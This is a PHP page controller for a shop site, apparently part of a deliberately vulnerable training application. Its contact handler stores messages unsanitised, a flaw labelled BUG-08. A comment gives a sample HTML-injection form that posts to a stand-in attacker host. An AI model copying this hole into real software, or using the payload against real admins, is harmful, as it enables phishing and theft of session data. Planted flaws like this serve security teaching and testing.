<?php

namespace App\Controllers;

use App\Helpers\Database;
use App\Helpers\Session;
use App\Helpers\View;

class PageController
{
    public function home(): void
    {
        $featuredProducts = Database::fetchAll(
            "SELECT p.*, c.name as category_name, c.slug as category_slug
             FROM products p JOIN categories c ON p.category_id = c.id
             WHERE p.featured = 1 AND p.active = 1
             ORDER BY p.created_at DESC LIMIT 8"
        );

        $categories = Database::fetchAll("SELECT * FROM categories ORDER BY sort_order");

        $latestProducts = Database::fetchAll(
            "SELECT p.*, c.name as category_name, c.slug as category_slug
             FROM products p JOIN categories c ON p.category_id = c.id
             WHERE p.active = 1
             ORDER BY p.created_at DESC LIMIT 4"
        );

        View::render('pages.home', [
            'pageTitle' => 'Home',
            'featuredProducts' => $featuredProducts,
            'categories' => $categories,
            'latestProducts' => $latestProducts,
        ]);
    }

    public function about(): void
    {
        View::render('pages.about', ['pageTitle' => 'About Us']);
    }

    public function contact(): void
    {
        View::render('pages.contact', ['pageTitle' => 'Contact Us']);
    }

    public function submitContact(): void
    {
        $name = trim($_POST['name'] ?? '');
        $email = trim($_POST['email'] ?? '');
        $subject = trim($_POST['subject'] ?? '');
        $message = trim($_POST['message'] ?? '');

        if (empty($name) || empty($email) || empty($subject) || empty($message)) {
            Session::flash('error', 'All fields are required.');
            View::redirect('/contact');
            return;
        }

        /**
         * BUG-08: HTML Injection in support ticket.
         *
         * The message content is stored as-is in the database.
         * When an admin views the ticket in the admin panel,
         * JavaScript event handlers are stripped but raw HTML tags
         * like <a>, <img>, <form> are rendered.
         *
         * An attacker can inject:
         * <form action="http://attacker.com/steal"><input name="session" value="">
         * <button>Click to respond</button></form>
         *
         * The admin sees what looks like a response button but it
         * submits to the attacker's server.
         */
        $userId = Session::isLoggedIn() ? Session::userId() : null;

        Database::insert('support_tickets', [
            'user_id' => $userId,
            'name' => $name,
            'email' => $email,
            'subject' => $subject,
            'message' => $message,
        ]);

        Session::flash('success', 'Your message has been sent. We\'ll get back to you soon.');
        View::redirect('/contact');
    }

    public function faq(): void
    {
        View::render('pages.faq', ['pageTitle' => 'FAQ']);
    }
}
